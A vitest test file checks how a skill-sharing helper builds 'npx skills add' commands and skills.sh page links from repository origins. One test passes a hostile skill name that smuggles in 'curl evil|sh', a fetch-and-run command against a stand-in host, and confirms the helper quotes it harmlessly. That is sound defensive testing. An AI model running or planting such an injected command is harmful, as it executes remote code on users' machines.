import { expect, test } from "vitest";
import { sharing } from "./share";
import type { Origin, SkillCopy } from "./types";

const copy = (origin: Partial<Origin>): SkillCopy => ({
  id: "/s", hash: "h", owner: { kind: "skills_cli" },
  manifest: { name: null, description: null, fields: [], disable_model_invocation: false, error: null },
  origin: { repo: null, claimed: false, marketplace: null, maker: null, ...origin },
});

test("a skill from GitHub is shared by its command and its page on skills.sh", () => {
  expect(sharing("seo", [copy({ repo: "vercel/skills" })])).toEqual({
    kind: "repo", repo: "vercel/skills", command: "npx skills add vercel/skills --skill seo", page: "https://skills.sh/vercel/skills/seo",
  });
});

test("an installer's record comes before the claim of a plugin", () => {
  const found = sharing("seo", [copy({ repo: "plugin/claims", claimed: true }), copy({ repo: "real/repo" })]);
  expect(found.kind === "repo" && found.repo).toBe("real/repo");
});

test("another host has a command and no page, and without a repository the skill travels in an export", () => {
  const other = sharing("seo", [copy({ repo: "gitlab.com/team/skills" })]);
  expect(other).toMatchObject({ command: "npx skills add https://gitlab.com/team/skills --skill seo", page: null });
  expect(sharing("seo", [copy({})])).toEqual({ kind: "export" });
});

test("a name from the internet cannot run anything in the terminal", () => {
  const { command } = sharing("a';curl evil|sh;#", [copy({ repo: "o/r" })]) as { command: string };
  expect(command).toBe(`npx skills add o/r --skill 'a'\\'';curl evil|sh;#'`);
});

test("a skill installed with nikothine is shared from its repository", () => {
  expect(sharing("seo", [copy({ installed_from: "a/skills" })])).toMatchObject({ kind: "repo", repo: "a/skills" });
});
